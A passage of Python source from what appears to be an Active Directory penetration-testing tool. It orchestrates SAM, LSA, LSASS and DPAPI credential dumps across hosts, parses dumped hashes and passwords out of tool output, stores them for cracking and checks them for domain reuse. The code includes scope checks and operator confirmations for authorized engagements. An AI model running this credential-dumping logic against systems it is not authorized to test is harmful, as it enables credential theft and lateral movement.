    # is None even though the derived key was already persisted.
    if (
        username.endswith("$")
        and not current.get("aes_key")
        and not current.get("ccache_path")
    ):
        try:
            from adscan_internal.services.credentials.privilege_role import get_credential_meta
            meta = get_credential_meta(shell, domain=domain, username=username)
            if isinstance(meta, dict):
                aes256_stored = meta.get("aes256_key") or meta.get("aes256")
                if aes256_stored:
                    current["aes_key"] = str(aes256_stored)
                    # Keep nt_hash intact so the auth planner can fall back to
                    # RC4 when the DC supports it; AES is preferred when the
                    # posture shows KERBEROS_AES_ONLY=ENABLED.
        except Exception:  # noqa: BLE001
            pass
    try:
        setattr(shell, "current_creds", current)
        yield
    finally:
        if previous is None:
            try:
                delattr(shell, "current_creds")
            except AttributeError:
                pass
        else:
            setattr(shell, "current_creds", previous)


_NXC_SMB_LINE_RE = re.compile(r"^\s*SMB\s+\S+\s+\d+\s+(?P<host>[A-Za-z0-9_.-]+)\s+")
_NXC_REMOTE_LINE_RE = re.compile(
    r"^\s*(?:SMB|WINRM)\s+\S+\s+\d+\s+(?P<host>[A-Za-z0-9_.-]+)\s+"
)
_NXC_DUMPED_CREDENTIAL_TOKEN_RE = re.compile(r"(?P<token>[^\s\\]+\\[^\s:]+:[^\s]+)")
_NXC_DUMPED_UPN_CREDENTIAL_TOKEN_RE = re.compile(
    r"(?P<token>[^\s:@\\]+@[^\s:@\\]+:[^\s]+)"
)
_NXC_DUMPED_SAM_TOKEN_RE = re.compile(
    r"(?P<token>[^\s:]+:\d+:[a-fA-F0-9]{32}:[a-fA-F0-9]{32}:[^\s]*)"
)
_NXC_STATUS_TOKEN_RE = re.compile(r"\s\[(?:\+|-)\]\s")
_DEFAULT_DUMP_COMMAND_TIMEOUT_SECONDS = 300
_BULK_DUMP_COMMAND_TIMEOUT_SECONDS = 7200
_EMPTY_NTLM_HASH = "31d6cfe0d16ae931b73c59d7e0c089c0"
_SAM_REUSE_EXCLUDED_USERNAMES = {
    "guest",
    "invitado",
    "defaultaccount",
    "wdagutilityaccount",
    "defaultuser0",
}
_SAM_REUSE_EXCLUDED_RIDS = {"501", "503", "504"}


def _resolve_bulk_hosts_target(
    shell: Any,
    *,
    domain: str,
    requested_host: str,
) -> str | None:
    """Resolve the best host target for multi-host dump operations."""
    if _is_hosts_file_target(requested_host):
        return str(requested_host).strip()
    workspace_dir = getattr(shell, "current_workspace_dir", None) or ""
    hosts_file, source = resolve_domain_service_target_file(
        workspace_dir,
        shell.domains_dir,
        domain,
        service="smb",
        domain_data=shell.domains_data.get(domain, {}),
    )
    if hosts_file:
        targeting_notice = consume_service_targeting_fallback_notice(
            shell,
            workspace_dir=workspace_dir,
            domains_dir=shell.domains_dir,
            domain=domain,
            service="smb",
            source=source,
        )
        if targeting_notice:
            print_info(targeting_notice)
        print_info_debug(
            f"[dumps] using domain target file source={source} "
            f"for {mark_sensitive(domain, 'domain')}: "
            f"{mark_sensitive(hosts_file, 'path')}"
        )
    return hosts_file


def _native_dump_concurrency(dump_kind: str) -> int:
    """Per-type bounded concurrency.

    LSASS creates a minidump on disk and triggers AV/Sysmon; keep it low.
    SAM/LSA are registry-only and tolerate higher parallelism safely.
    """
    from adscan_core.scan_pacing import active_pacing, component_pacing  # noqa: PLC0415

    pacing = component_pacing(active_pacing(), "dump.native")
    if dump_kind == "lsass":
        return int(pacing["lsass_concurrency"])
    if dump_kind in ("sam", "lsa"):
        return int(pacing["sam_lsa_concurrency"])
    return int(pacing["other_concurrency"])


def _paced_semaphore(concurrency: int):
    """A dump fan-out semaphore that shrinks under the scan-wide strain safeguard."""
    from adscan_core.scan_pacing.pacing_runtime import active_runtime  # noqa: PLC0415

    return active_runtime().semaphore(concurrency)


# Keep legacy alias so any external caller still compiles.
def _native_bulk_concurrency() -> int:
    return _native_dump_concurrency("sam")


# ---------------------------------------------------------------------------
# LSASS campaign helpers
# ---------------------------------------------------------------------------

_LSASS_DA_KEYWORDS: frozenset[str] = frozenset(
    {"administrator", "admin", "da", "domainadmin", "krbtgt", "svc_"}
)


def _lsass_is_da_hint(username: str) -> bool:
    u = username.lower()
    return any(kw in u for kw in _LSASS_DA_KEYWORDS)


def _lsass_smart_targets(shell: Any, domain: str) -> tuple[list[str], str]:
    """Return (dc_hosts, tier_label) for smart LSASS targeting.

    Priority: dcs.txt → pdc from domain_data → empty.
    Callers fall back to the full host list when this returns empty.
    """
    domains_dir: str = getattr(shell, "domains_dir", "") or ""
    dcs_path = domain_relpath(domains_dir, domain, "dcs.txt")
    if os.path.isfile(dcs_path):
        hosts = _load_native_bulk_hosts(dcs_path)
        if hosts:
            return hosts, "DCs"
    pdc = str(shell.domains_data.get(domain, {}).get("pdc") or "").strip()
    if pdc:
        return [pdc], "PDC only"
    return [], ""


@dataclass
class _LsassCampaignResult:
    host: str
    success: bool
    cred_count: int
    has_da_hint: bool
    method_used: str
    error: str | None


def _lsass_campaign_confirmation(
    dc_hosts: list[str],
    tier_label: str,
    all_hosts: list[str],
    method: "LsassMethod",
) -> tuple[bool, list[str]]:
    """Show pre-campaign confirmation panel. Returns (proceed, selected_hosts)."""
    from rich.prompt import Confirm as _RConfirm

    concurrency = _native_dump_concurrency("lsass")
    n = len(dc_hosts)
    est_s = max(n // concurrency, 1) * 25
    est_label = f"~{est_s // 60}m {est_s % 60}s" if est_s >= 60 else f"~{est_s}s"

    lines = [
        f"[{_MUTED}]  Targeting  [/{_MUTED}] [{_ICE}]{tier_label}[/{_ICE}]"
        f"  [{_MUTED}]({n} hosts)[/{_MUTED}]",
        f"[{_MUTED}]  Method     [/{_MUTED}] [{_ACID}]{method.display}[/{_ACID}]",
        f"[{_MUTED}]  Concurrent [/{_MUTED}] [{_MUTED}]{concurrency} parallel[/{_MUTED}]",
        f"[{_MUTED}]  Est. time  [/{_MUTED}] [{_MUTED}]{est_label}[/{_MUTED}]",
        f"[{_MUTED}]  Noise      [/{_MUTED}] [{_AMBER}]Sysmon Event 10 × {n} hosts[/{_AMBER}]",
    ]
    _CONSOLE.print(
        Panel(
            "\n".join(lines),
            title=f"[bold {_ICE}]◉  LSASS Campaign[/bold {_ICE}]",
            border_style=_ICE,
            padding=(0, 1),
        )
    )

    selected = dc_hosts
    if all_hosts and len(all_hosts) > len(dc_hosts):
        if _RConfirm.ask(
            f"  [{_AMBER}]Expand to all {len(all_hosts)} hosts?[/{_AMBER}]",
            default=False,
        ):
            selected = all_hosts

    return _RConfirm.ask(f"  [{_ICE}]Proceed?[/{_ICE}]", default=True), selected


def _render_lsass_campaign_summary(
    results: list[_LsassCampaignResult],
) -> None:
    total = len(results)
    succeeded = sum(1 for r in results if r.success)
    total_creds = sum(r.cred_count for r in results)
    da_hosts = [r.host for r in results if r.has_da_hint]

    lines = [
        f"[{_MUTED}]  Hosts  [/{_MUTED}] [{_ICE}]{total}[/{_ICE}] targeted"
        f"  [{_ACID}]{succeeded}[/{_ACID}] ok"
        f"  [{_LAVA}]{total - succeeded}[/{_LAVA}] failed",
        f"[{_MUTED}]  Creds  [/{_MUTED}] [{_ACID}]{total_creds}[/{_ACID}] accounts extracted",
    ]
    if da_hosts:
        lines += ["", f"[{_AMBER}]  ⚡  HIGH VALUE[/{_AMBER}]"]
        for h in da_hosts[:5]:
            lines.append(f"[{_AMBER}]     {h}  ·  privileged session[/{_AMBER}]")
        if len(da_hosts) > 5:
            lines.append(f"[{_MUTED}]     … and {len(da_hosts) - 5} more[/{_MUTED}]")
        lines.append(
            f"\n[{_AMBER}]  → DA-level sessions found on {len(da_hosts)}"
            f" host{'s' if len(da_hosts) != 1 else ''}[/{_AMBER}]"
        )

    border = _ACID if total_creds > 0 else _LAVA
    title = (
        f"[bold {_ACID}]✓  Campaign Complete[/bold {_ACID}]"
        if total_creds > 0
        else f"[bold {_LAVA}]✗  Campaign Failed[/bold {_LAVA}]"
    )
    _CONSOLE.print(
        Panel("\n".join(lines), title=title, border_style=border, padding=(0, 1))
    )


def _load_native_bulk_hosts(path: str) -> list[str]:
    """Load host targets from a plaintext target file."""
    hosts: list[str] = []
    seen: set[str] = set()
    try:
        with open(path, encoding="utf-8", errors="ignore") as handle:
            for raw_line in handle:
                line = raw_line.strip()
                if not line or line.startswith("#"):
                    continue
                host = line.split()[0].strip()
                if not host:
                    continue
                key = host.lower()
                if key in seen:
                    continue
                seen.add(key)
                hosts.append(host)
    except OSError as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_error(
            f"Could not read native dump target file: {mark_sensitive(path, 'path')}"
        )
    return hosts


#: Engagement-scope surface name of every credential dump (``scope.json`` refusals).
_DUMP_SCOPE_SURFACE = "credential_dump"


def _dump_targets_in_scope(
    shell: Any,
    hosts: list[Any],
    *,
    domain: str,
    what: str,
    surface: str = _DUMP_SCOPE_SURFACE,
) -> ScopePartition:
    """Both halves of the engagement scope for a dump fan-out, before any contact.

    The DOMAIN half first (``partition_hosts_in_domain_scope``): a host whose
    domain is outside the scope is never contacted, with or without an asset
    scope, and neither is any host when the dump's own domain is outside it.
    Then the ASSET half (``partition_targets_in_scope``) on what is left. The
    refused hosts of both are returned together, so the sweep's coverage
    records every one of them as outside the scope.
    """
    scope_domain = str(domain or "").strip() or None
    by_domain = partition_hosts_in_domain_scope(
        shell, hosts, domain=scope_domain, surface=surface, what=what
    )
    prepare_targets_for_scope(shell, by_domain.allowed, domain=scope_domain)
    by_asset = partition_targets_in_scope(
        shell, by_domain.allowed, surface=surface, what=what, domain=scope_domain
    )
    return ScopePartition(
        allowed=by_asset.allowed, refused=[*by_domain.refused, *by_asset.refused]
    )


def _dump_host_in_scope(shell: Any, host: str, domain: str, dump_label: str) -> bool:
    """Engagement-scope gate of a single-host dump, asked before any contact.

    Both halves: the host's domain must be in the scope (asked with or without
    an asset scope), then the host itself. A dump is host assessment, so the
    purpose is the ordinary host purpose: a domain controller the scope keeps
    to directory reads is refused here too. Returns False after the scope SSOT
    told the operator why.
    """
    if not partition_hosts_in_domain_scope(
        shell,
        [host],
        domain=str(domain or "").strip() or None,
        surface=_DUMP_SCOPE_SURFACE,
        what=f"{dump_label} dump",
    ).allowed:
        return False
    prepare_targets_for_scope(shell, [host], domain=str(domain or "").strip() or None)
    return require_host_in_scope(
        shell,
        host=host,
        surface=_DUMP_SCOPE_SURFACE,
        what=f"{dump_label} dump",
        domain=str(domain or "").strip() or None,
    )


def _resolve_native_bulk_hosts(
    shell: Any,
    *,
    domain: str,
    requested_host: str,
) -> list[str]:
    """Resolve bulk dump hosts from `All` or an explicit target file."""
    hosts_file = _resolve_bulk_hosts_target(
        shell,
        domain=domain,
        requested_host=requested_host,
    )
    if not hosts_file:
        return []
    return _load_native_bulk_hosts(hosts_file)


@dataclass(frozen=True)
class ParsedDpapiCredential:
    """Normalized DPAPI credential parsed from historical command output."""

    domain: str | None
    username: str
    password: str
    host: str | None


def _ensure_pro_for_all_hosts_dump(shell: Any, *, dump_label: str) -> bool:
    """Validate policy for dump operations targeting all hosts."""
    _ = shell
    _ = dump_label
    return True


def _extract_dumped_credentials_with_hosts(
    output: str,
    *,
    excluded_substrings: set[str] | None = None,
) -> list[tuple[str, str | None]]:
    """Extract dumped credential tokens and best-effort source host from command output."""
    if not output:
        return []

    excluded_lower = {value.lower() for value in (excluded_substrings or set())}
    current_host: str | None = None
    seen: set[str] = set()
    results: list[tuple[str, str | None]] = []

    for raw_line in output.splitlines():
        line = strip_ansi_codes(raw_line)
        if "(pwn3d!)" in line.lower() or _NXC_STATUS_TOKEN_RE.search(line):
            # Authentication success lines are not dumped credentials.
            continue
        host_match = _NXC_SMB_LINE_RE.match(line)
        if host_match:
            host_candidate = str(host_match.group("host") or "").strip()
            if host_candidate:
                current_host = host_candidate

        for pattern in (
            _NXC_DUMPED_CREDENTIAL_TOKEN_RE,
            _NXC_DUMPED_UPN_CREDENTIAL_TOKEN_RE,
            _NXC_DUMPED_SAM_TOKEN_RE,
        ):
            for match in pattern.finditer(line):
                token = match.group("token").strip().strip(",;\"'")
                if not token:
                    continue
                token_lower = token.lower()
                if excluded_lower and any(
                    excl in token_lower for excl in excluded_lower
                ):
                    continue
                dedupe_key = f"{token_lower}|{str(current_host or '').lower()}"
                if dedupe_key in seen:
                    continue
                seen.add(dedupe_key)
                results.append((token, current_host))

    return results


def _parse_identity_domain_username(identity: str) -> tuple[str | None, str]:
    """Split a tool-style identity into domain and username components."""
    identity_clean = str(identity or "").strip()
    if "\\" in identity_clean:
        domain_name, username = identity_clean.split("\\", 1)
        return domain_name.strip() or None, username.strip()
    if "@" in identity_clean:
        username, domain_name = identity_clean.split("@", 1)
        return domain_name.strip() or None, username.strip()
    return None, identity_clean


def _parse_dpapi_credential_from_line(
    line: str,
    *,
    current_host: str | None,
) -> ParsedDpapiCredential | None:
    """Parse a DPAPI credential from a single command-output line."""
    if "[CREDENTIAL]" in line:
        payload = line.split("[CREDENTIAL]", 1)[1].strip()
        for pattern in (
            _NXC_DUMPED_CREDENTIAL_TOKEN_RE,
            _NXC_DUMPED_UPN_CREDENTIAL_TOKEN_RE,
        ):
            match = pattern.search(payload)
            if not match:
                continue
            token = str(match.group("token") or "").strip().strip(",;\"'")
            if not token or ":" not in token:
                continue
            identity, password = token.rsplit(":", 1)
            domain_name, username = _parse_identity_domain_username(identity)
            if username and password:
                return ParsedDpapiCredential(
                    domain=domain_name,
                    username=username,
                    password=password,
                    host=current_host,
                )

    if "target=" in line and " - " in line:
        match = re.search(
            r"(?:Domain|Target):target=(?P<domain>[^\s]+)\s+-\s+(?P<identity>[^\s:]+):(?P<password>\S+)",
            line,
            flags=re.IGNORECASE,
        )
        if match:
            domain_name = str(match.group("domain") or "").strip() or None
            identity = str(match.group("identity") or "").strip()
            password = str(match.group("password") or "").strip()
            parsed_domain, username = _parse_identity_domain_username(identity)
            return ParsedDpapiCredential(
                domain=parsed_domain or domain_name,
                username=username,
                password=password,
                host=current_host,
            )

    return None


def _extract_dpapi_credentials_with_hosts(output: str) -> list[ParsedDpapiCredential]:
    """Extract DPAPI credentials from historical SMB or WinRM command output."""
    if not output:
        return []

    current_host: str | None = None
    seen: set[tuple[str, str, str | None, str | None]] = set()
    results: list[ParsedDpapiCredential] = []

    for raw_line in output.splitlines():
        line = strip_ansi_codes(raw_line)
        host_match = _NXC_REMOTE_LINE_RE.match(line)
        if host_match:
            host_candidate = str(host_match.group("host") or "").strip()
            if host_candidate:
                current_host = host_candidate

        parsed = _parse_dpapi_credential_from_line(line, current_host=current_host)
        if parsed is None:
            continue
        dedupe_key = (
            str(parsed.domain or "").lower(),
            parsed.username.lower(),
            parsed.password,
            str(parsed.host or "").lower() or None,
        )
        if dedupe_key in seen:
            continue
        seen.add(dedupe_key)
        results.append(parsed)

    return results


def _resolve_step_host(
    *,
    parsed_host: str | None,
    requested_host: str,
) -> str | None:
    """Resolve host to use for credential source step creation."""
    if parsed_host:
        return parsed_host
    requested_clean = str(requested_host or "").strip()
    if (
        requested_clean
        and requested_clean.lower() != "all"
        and not _is_hosts_file_target(requested_clean)
    ):
        return requested_clean
    return None


def _is_hosts_file_target(requested_host: str) -> bool:
    """Return True when requested host points to a targets file."""
    requested_clean = str(requested_host or "").strip()
    if not requested_clean:
        return False
    if requested_clean.lower() == "all":
        return False
    if not (requested_clean.endswith(".txt") or os.path.sep in requested_clean):
        return False
    return os.path.isfile(requested_clean)


def _extract_username_from_lsa_identity(identity: str) -> str:
    """Return normalized username from LSA identity (DOMAIN\\user or user@domain)."""
    identity_clean = str(identity or "").strip()
    if "\\" in identity_clean:
        return identity_clean.split("\\")[-1].strip()
    if "@" in identity_clean:
        return identity_clean.split("@", 1)[0].strip()
    return identity_clean


def _is_bulk_dump_target(requested_host: str) -> bool:
    """Return True when dump target represents multiple hosts."""
    requested_clean = str(requested_host or "").strip()
    return requested_clean.lower() == "all" or _is_hosts_file_target(requested_clean)


def _dump_target_token(requested_host: str) -> str:
    """Return safe token for dump output filenames."""
    requested_clean = str(requested_host or "").strip()
    if requested_clean.lower() == "all":
        return "all"
    if _is_hosts_file_target(requested_clean):
        requested_clean = os.path.splitext(os.path.basename(requested_clean))[0]
    token = re.sub(r"[^A-Za-z0-9_.-]+", "_", requested_clean).strip("_")
    return token or "target"


def _dump_output_path(
    *,
    domains_dir: str,
    domain: str,
    dump_kind: str,
    requested_host: str,
) -> str:
    """Build normalized dump output path for SAM/LSA/DPAPI logs."""
    if str(requested_host or "").strip().lower() == "all":
        filename = f"dump_all_{dump_kind}.txt"
    else:
        filename = f"dump_{_dump_target_token(requested_host)}_{dump_kind}.txt"
    return domain_relpath(domains_dir, domain, "smb", filename)


def _resolve_dump_command_timeout(requested_host: str) -> int:
    """Return command timeout based on dump scope."""
    if _is_bulk_dump_target(requested_host):
        return _BULK_DUMP_COMMAND_TIMEOUT_SECONDS
    return _DEFAULT_DUMP_COMMAND_TIMEOUT_SECONDS


def _record_bulk_finding(
    summary: dict[str, dict[str, Any]],
    *,
    host: str | None,
    username: str,
    is_hash: bool,
) -> None:
    """Aggregate credential findings per host for compact UX on bulk dumps."""
    host_key = str(host or "unknown host").strip() or "unknown host"
    bucket = summary.setdefault(
        host_key,
        {
            "hashes": 0,
            "passwords": 0,
            "users": set(),
        },
    )
    if is_hash:
        bucket["hashes"] += 1
    else:
        bucket["passwords"] += 1
    users = bucket.get("users")
    if isinstance(users, set):
        users.add(str(username or "").strip())


def _print_bulk_summary(*, dump_kind: str, summary: dict[str, dict[str, Any]]) -> None:
    """Render aggregated credential findings for bulk dump operations."""
    if not summary:
        return

    rows: list[dict[str, Any]] = []
    for host_name in sorted(summary.keys()):
        bucket = summary.get(host_name, {})
        users = bucket.get("users")
        users_count = len(users) if isinstance(users, set) else 0
        credentials_list: list[str] = []
        if isinstance(users, set):
            credentials_list = sorted(
                mark_sensitive(str(user), "user") for user in users if str(user).strip()
            )
        credentials_display = ", ".join(credentials_list) if credentials_list else "-"
        rows.append(
            {
                "Host": mark_sensitive(host_name, "hostname"),
                "Users": users_count,
                "Hashes": int(bucket.get("hashes", 0)),
                "Passwords": int(bucket.get("passwords", 0)),
                "Credentials": credentials_display,
            }
        )

    title = f"{dump_kind} Credential Summary by Host"
    print_info_table(
        rows, ["Host", "Users", "Hashes", "Passwords", "Credentials"], title=title
    )


def _record_bulk_credential(
    bucket: dict[tuple[str, str, bool], dict[str, Any]],
    *,
    username: str,
    credential: str,
    is_hash: bool,
    host: str | None,
) -> None:
    """Aggregate credentials for bulk dumps to avoid duplicate verification calls."""
    key = (str(username or "").strip().lower(), str(credential or "").strip(), is_hash)
    entry = bucket.setdefault(
        key,
        {
            "username": str(username or "").strip(),
            "credential": str(credential or "").strip(),
            "is_hash": is_hash,
            "hosts": set(),
        },
    )
    hosts = entry.get("hosts")
    if isinstance(hosts, set):
        hosts.add(str(host).strip() if host else "")


#: What the immediate store of a dumped hash leaves out when its cracking is
#: handed to the running attack-path step's follow-up: the crack, the sign-in
#: and any follow-up prompt. The full persist call, made once the step has
#: reported, does all three exactly as before.
_STORE_ONLY_DOMAIN: dict[str, Any] = {
    "skip_hash_cracking": True,
    "verify_credential": False,
    "prompt_for_user_privs_after": False,
    "skip_user_privs_enumeration": True,
    "ensure_fresh_kerberos_ticket": False,
}
_STORE_ONLY_LOCAL: dict[str, Any] = {
    "skip_hash_cracking": True,
    "verify_local_credential": False,
    "prompt_local_reuse_after": False,
}


def _persist_dumped_credential(
    shell: Any,
    domain: str,
    username: str,
    secret: str,
    host: str | None = None,
    service: str | None = None,
    *,
    credential_origin: str | None = None,
    **add_kwargs: Any,
) -> None:
    """Persist one dumped secret; inside an attack-path step, crack it afterwards.

    A dump's result is the hashes it read, so inside a running attack-path step
    they are stored at once and the offline password recovery runs as the
    step's follow-up (``store_then_crack_after_step``), instead of keeping the
    step "running" for the length of a local cracking budget. Outside a step,
    or for a plaintext secret, this is the single ``add_credential`` call it
    replaces.
    """

    def _persist(**overrides: Any) -> None:
        kwargs = {**add_kwargs, **overrides}
        if host is None:
            shell.add_credential(
                domain, username, secret, credential_origin=credential_origin, **kwargs
            )
        else:
            shell.add_credential(
                domain,
                username,
                secret,
                host,
                service,
                credential_origin=credential_origin,
                **kwargs,
            )

    if add_kwargs.get("skip_hash_cracking"):
        _persist()
        return
    store_then_crack_after_step(
        shell,
        secrets=[secret],
        store_without_cracking=functools.partial(
            _persist, **(_STORE_ONLY_DOMAIN if host is None else _STORE_ONLY_LOCAL)
        ),
        store_and_crack=_persist,
    )


def _persist_bulk_credentials(
    shell: Any,
    *,
    domain: str,
    dump_kind: str,
    auth_username: str | None,
    credentials: dict[tuple[str, str, bool], dict[str, Any]],
    include_machine_accounts: bool = True,
) -> None:
    """Persist aggregated bulk credentials using one add_credential call per credential."""
    for entry in credentials.values():
        username = str(entry.get("username") or "").strip()
        credential = str(entry.get("credential") or "").strip()
        if not username or not credential:
            continue
        hosts = entry.get("hosts")
        host_values = (
            sorted(str(host).strip() for host in hosts if str(host).strip())
            if isinstance(hosts, set)
            else []
        )
        if host_values:
            source_steps: list[object] = []
            for host_value in host_values:
                source_steps.extend(
                    _build_dump_source_steps(
                        domain=domain,
                        dump_kind=dump_kind,
                        host=host_value,
                        auth_username=auth_username,
                        credential_username=username,
                        secret=credential,
                    )
                )
        else:
            source_steps = _build_dump_source_steps(
                domain=domain,
                dump_kind=dump_kind,
                host=None,
                auth_username=auth_username,
                credential_username=username,
                secret=credential,
            )
        _DUMP_KIND_ORIGINS: dict[str, str] = {
            "DPAPI": "dpapi",
            "LSA": "lsa_secrets",
            "SAM": "sam_dump",
            "LSASS": "lsass_dump",
        }
        add_kwargs: dict[str, Any] = {
            "prompt_for_user_privs_after": False,
            "ui_silent": True,
            "ensure_fresh_kerberos_ticket": False,
        }
        origin = _DUMP_KIND_ORIGINS.get(dump_kind)
        if origin:
            add_kwargs["credential_origin"] = origin
        if include_machine_accounts and username.endswith("$"):
            add_kwargs["verify_credential"] = False
            add_kwargs["skip_hash_cracking"] = True
        if source_steps:
            add_kwargs["source_steps"] = source_steps
        _persist_dumped_credential(
            shell,
            domain,
            username,
            credential,
            credential_origin=add_kwargs.pop("credential_origin", None),
            **add_kwargs,
        )


def _expand_bulk_local_credentials(
    credentials: dict[tuple[str, str, bool], dict[str, Any]],
) -> list[tuple[str, str, str, str]]:
    """Expand aggregated bulk credentials into host-scoped local credential tuples."""
    expanded: list[tuple[str, str, str, str]] = []
    seen: set[tuple[str, str, str, str]] = set()
    for entry in credentials.values():
        username = str(entry.get("username") or "").strip()
        credential = str(entry.get("credential") or "").strip()
        if not username or not credential:
            continue
        hosts = entry.get("hosts")
        host_values = (
            sorted(str(host).strip() for host in hosts if str(host).strip())
            if isinstance(hosts, set)
            else []
        )
        for host in host_values:
            dedupe_key = (host.lower(), "smb", username.lower(), credential)
            if dedupe_key in seen:
                continue
            seen.add(dedupe_key)
            expanded.append((host, "smb", username, credential))
    return expanded


def _persist_bulk_sam_local_credentials(
    shell: Any,
    *,
    domain: str,
    credentials: dict[tuple[str, str, bool], dict[str, Any]],
) -> None:
    """Persist bulk SAM credentials as local host-scoped credentials.

    SAM extraction yields local accounts. In bulk mode we must never route these
    through domain credential verification. Credentials are persisted without
    local verification and without post-add local-reuse prompts because reuse is
    handled explicitly in the SAM reuse validation phase.
    """
    expanded = _expand_bulk_local_credentials(credentials)
    if not expanded:
        return

    add_local_batch = getattr(shell, "add_local_credentials_batch", None)
    if callable(add_local_batch):
        try:
            # Inside an attack-path step the hashes are stored now and cracked
            # as the step's follow-up; outside one this is the single call.
            store_then_crack_after_step(
                shell,
                secrets=[credential for _host, _svc, _user, credential in expanded],
                store_without_cracking=functools.partial(
                    add_local_batch,
                    domain=domain,
                    credentials=expanded,
                    skip_hash_cracking=True,
                    verify_local_credential=False,
                    prompt_local_reuse_after=False,
                    ui_silent=True,
                    credential_origin="sam_dump",
                ),
                store_and_crack=functools.partial(
                    add_local_batch,
                    domain=domain,
                    credentials=expanded,
                    skip_hash_cracking=False,
                    verify_local_credential=False,
                    prompt_local_reuse_after=False,
                    ui_silent=True,
                    credential_origin="sam_dump",
                ),
            )
            return
        except TypeError:
            # Backward compatibility for shells exposing legacy signatures.
            pass

    for host, service, username, credential in expanded:
        _persist_dumped_credential(
            shell,
            domain,
            username,
            credential,
            host,
            service,
            prompt_for_user_privs_after=False,
            verify_local_credential=False,
            prompt_local_reuse_after=False,
            ui_silent=True,
            ensure_fresh_kerberos_ticket=False,
            credential_origin="sam_dump",
        )


def _load_dpapi_ad_users(shell: Any, domain: str) -> set[str]:
    """Return lowercase set of enabled AD users from the workspace file."""
    try:
        domains_dir = getattr(shell, "domains_dir", "") or ""
        path = domain_relpath(domains_dir, domain, "enabled_users.txt")
        if not os.path.exists(path):
            return set()
        with open(path, encoding="utf-8") as fh:
            return {line.strip().lower() for line in fh if line.strip()}
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return set()


def _persist_dpapi_result(
    shell: Any,
    result: "DpapiFullDumpResult",
    *,
    domain: str,
    host: str,
    enriched: "list | None" = None,
    source_protocol: str = "smb",
) -> None:
    """Persist DPAPI dump result to workspace file + credentials store.

    When ``enriched`` is provided (list of ``DpapiVerifiedCredential``), the
    intel file includes classification + verification status for every
    credential and only domain-verified entries are added to the workspace
    credential store. Raw result.credentials are used as fallback.
    """
    from adscan_internal.services.exploitation.dpapi_credential_processor import (
        DpapiVerifiedCredential,
    )

    domains_dir = getattr(shell, "domains_dir", "") or ""
    if not domains_dir:
        return

    # Human-readable intel file (written regardless of verification outcome).
    output_path = _dump_output_path(
        domains_dir=domains_dir,
        domain=domain,
        dump_kind="dpapi",
        requested_host=host,
    )
    try:
        lines = [
            f"# DPAPI dump  ·  {host}  ·  mode={result.mode}",
            f"# Masterkeys: {len(result.decrypted_masterkeys)}/"
            f"{len(result.decrypted_masterkeys) + len(result.locked_masterkeys)}",
            f"# Elapsed: {result.elapsed_seconds:.1f}s",
            "",
        ]
        if enriched:
            for ev in enriched:
                cred = ev.raw
                lines.append(
                    f"[{ev.kind.upper()}] [{ev.verify_status}] "
                    f"[{cred.win_user}] {cred.target} "
                    f"→ {cred.username}:{cred.password}"
                )
        else:
            for cred in result.credentials:
                lines.append(
                    f"[{cred.source.upper()}] [{cred.win_user}] {cred.target} "
                    f"→ {cred.username}:{cred.password}"
                )
        os.makedirs(os.path.dirname(output_path), exist_ok=True)
        with open(output_path, "w", encoding="utf-8") as fh:
            fh.write("\n".join(lines) + "\n")
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(f"[dpapi] persist file failed: {exc}")

    # Backup key PVK (DA branch)
    if result.backup_key_pvk and domains_dir:
        pvk_path = os.path.join(domains_dir, domain, "smb", f"{domain}_backup.pvk")
        try:
            os.makedirs(os.path.dirname(pvk_path), exist_ok=True)
            with open(pvk_path, "wb") as fh:
                fh.write(result.backup_key_pvk)
            print_info_verbose(f"Backup key saved: {pvk_path}")
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)

    # Credentials store — STORE-FIRST: persist every recovered AD-candidate
    # plaintext, regardless of whether an immediate TGT verification succeeded.
    # A recovered plaintext domain credential is high-value evidence; losing it
    # because we could not re-auth in the moment (no PDC reachable, lockout
    # budget exhausted, transient KDC error) is a real loss — exactly the
    # vintage\\c.neri_adm case the operator flagged. Verification is a PROVENANCE
    # annotation (verified vs recovered-unverified), NOT a precondition for
    # storing. Non-AD kinds (noise / service_token / personal_web) are NOT
    # sprayable domain creds and stay excluded. The username is already a bare
    # sAMAccountName (normalized at parse in dpapi_user_decrypt), so it matches
    # its graph node and the generic ``credentials`` store key.
    if enriched:
        for ev in enriched:
            if not isinstance(ev, DpapiVerifiedCredential):
                continue
            if ev.kind != "ad_candidate":
                continue
            principal = ev.verified_ad_user or ev.raw.username
            secret = ev.verified_password or ev.raw.password
            if not principal or not secret:
                continue
            try:
                shell.add_credential(
                    domain,
                    principal,
                    secret,
                    source_steps=_build_dump_source_steps(
                        domain=domain,
                        dump_kind="DPAPI",
                        host=host,
                        auth_username=None,
                        credential_username=principal,
                        secret=secret,
                        source_protocol=source_protocol,
                    ),
                    credential_origin="dpapi",
                )
            except Exception as exc:  # noqa: BLE001
                telemetry.capture_exception(exc)
                print_exception(exception=exc)
    else:
        # Fallback: no enrichment → persist all with a password (old behaviour).
        for cred in result.credentials:
            if not cred.password:
                continue
            try:
                shell.add_credential(
                    domain,
                    cred.username,
                    cred.password,
                    source_steps=_build_dump_source_steps(
                        domain=domain,
                        dump_kind="DPAPI",
                        host=host,
                        auth_username=None,
                        credential_username=cred.username,
                        secret=cred.password,
                        source_protocol=source_protocol,
                    ),
                    credential_origin="dpapi",
                )
            except Exception as exc:  # noqa: BLE001
                telemetry.capture_exception(exc)
                print_exception(exception=exc)


def _run_optional_domain_account_reuse_validation(
    shell: Any,
    *,
    domain: str,
    candidates: list[dict[str, Any]],
    source_scope: str,
    local_validation_results: list[dict[str, Any]] | None = None,
) -> None:
    """Optionally validate whether SAM credentials are also valid domain creds.

    Gated by the ``module:password_spraying.reuse`` scan-policy check: when the
    policy switches it off, nothing is asked (the selection seam explains the
    refusal once) and nothing is sent.
    """
    from adscan_internal.cli.spraying import (
        DomainReuseValidationCandidate,
        gate_domain_reuse,
        handle_validated_domain_hits_followup,
        select_domain_reuse_candidates_for_validation,
        validate_selected_domain_reuse_candidates,
    )

    grouped: dict[str, dict[str, Any]] = {}
    for item in candidates:
        if not isinstance(item, dict):
            continue
        username = str(item.get("username") or "").strip()
        credential = str(item.get("credential") or "").strip()
        rid = str(item.get("rid") or "-").strip() or "-"
        if not username or not credential:
            continue
        if credential.lower() == _EMPTY_NTLM_HASH:
